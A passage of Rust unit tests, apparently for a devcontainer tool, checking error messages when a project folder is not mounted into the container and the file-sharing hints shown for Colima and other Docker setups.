            std::fs::create_dir_all(root.join(".devcontainer")).unwrap();
            std::fs::write(root.join("main.py"), "print(1)\n").unwrap();
            std::fs::write(root.join(".devcontainer/devcontainer.json"), r#"{ "image": "alpine:3.20", "postCreateCommand": "touch made" }"#).unwrap();
            let config = find_config(&root).unwrap();
            let dc = parse(&std::fs::read_to_string(&config).unwrap(), &config, &root).unwrap();
            let err = up(&docker_path, &dc, &root, false, &mut log).unwrap_err();
            assert!(err.contains("empty inside the container") && err.contains("outside it"), "{err}");
            assert!(state(&docker_path, &container_name(&root)).is_none(), "the broken container is removed");
            let _ = std::fs::remove_dir_all(&root);
        }
    }

    #[test]
    fn mount_hints() {
        let home = Path::new("/Users/me");
        let outside = mount_hint(Path::new("/opt/proj"), true, Some(home));
        assert!(outside.contains("/opt/proj is outside it") && outside.contains("colima start --edit"), "{outside}");
        let inside = mount_hint(Path::new("/Users/me/proj"), true, Some(home));
        assert!(inside.contains("isn't sharing /Users/me/proj"), "{inside}");
        let other = mount_hint(Path::new("/opt/proj"), false, Some(home));
        assert!(other.contains("File sharing") && !other.contains("Colima"), "{other}");
    }
}
